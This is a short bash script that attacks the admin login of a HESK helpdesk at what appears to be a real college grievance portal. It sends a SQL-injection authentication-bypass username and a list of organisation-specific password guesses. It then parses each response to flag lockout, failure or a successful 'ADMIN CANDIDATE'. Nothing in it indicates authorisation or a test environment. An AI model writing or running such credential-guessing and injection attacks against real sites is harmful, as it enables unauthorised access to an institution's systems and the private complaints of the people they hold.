#!/bin/bash
# HESK admin login attempts: SQLi auth-bypass + strong password guesses
cd /home/noor/PVG
UA="Mozilla/5.0 (X11; Linux x86_64) Chrome/125"
J=recon/hesk_login_jar.txt
# attempt format: "user|pass"
ATTEMPTS=(
  "admin'-- |x"
  "admin|admin123"
  "admin|Pvg@123"
  "admin|Admin@123"
  "admin|pvgcoet@123"
)
for a in "${ATTEMPTS[@]}"; do
  user="${a%%|*}"; pass="${a##*|}"
  rm -f $J
  resp=$(curl -sk -m 15 -A "$UA" -c $J -b $J \
    --data-urlencode "user=$user" \
    --data-urlencode "pass=$pass" \
    -d "remember_user=NOTHANKS&a=do_login&HESK_PATH=../" \
    "https://grievance.pvgcoet.ac.in/admin/index.php")
  verdict=$(echo "$resp" | python3 -c "
import re,sys
h=sys.stdin.read()
b=re.sub(r'<script[\s\S]*?</script>','',h); b=re.sub(r'<[^>]+>',' ',b); b=re.sub(r'\s+',' ',b)
if 'locked out' in b.lower(): print('LOCKED')
elif re.search(r'dashboard|welcome|logout|log out|admin home|system status', b, re.I): print('SUCCESS')
elif re.search(r'invalid|incorrect|error|not match', b, re.I): print('FAIL')
else: print('UNKNOWN: '+b[:120])")
  echo "[$user / $pass] => $verdict"
  if [[ "$verdict" == "SUCCESS" ]]; then echo ">>> ADMIN CANDIDATE: $user / $pass"; break; fi
  sleep 2
done
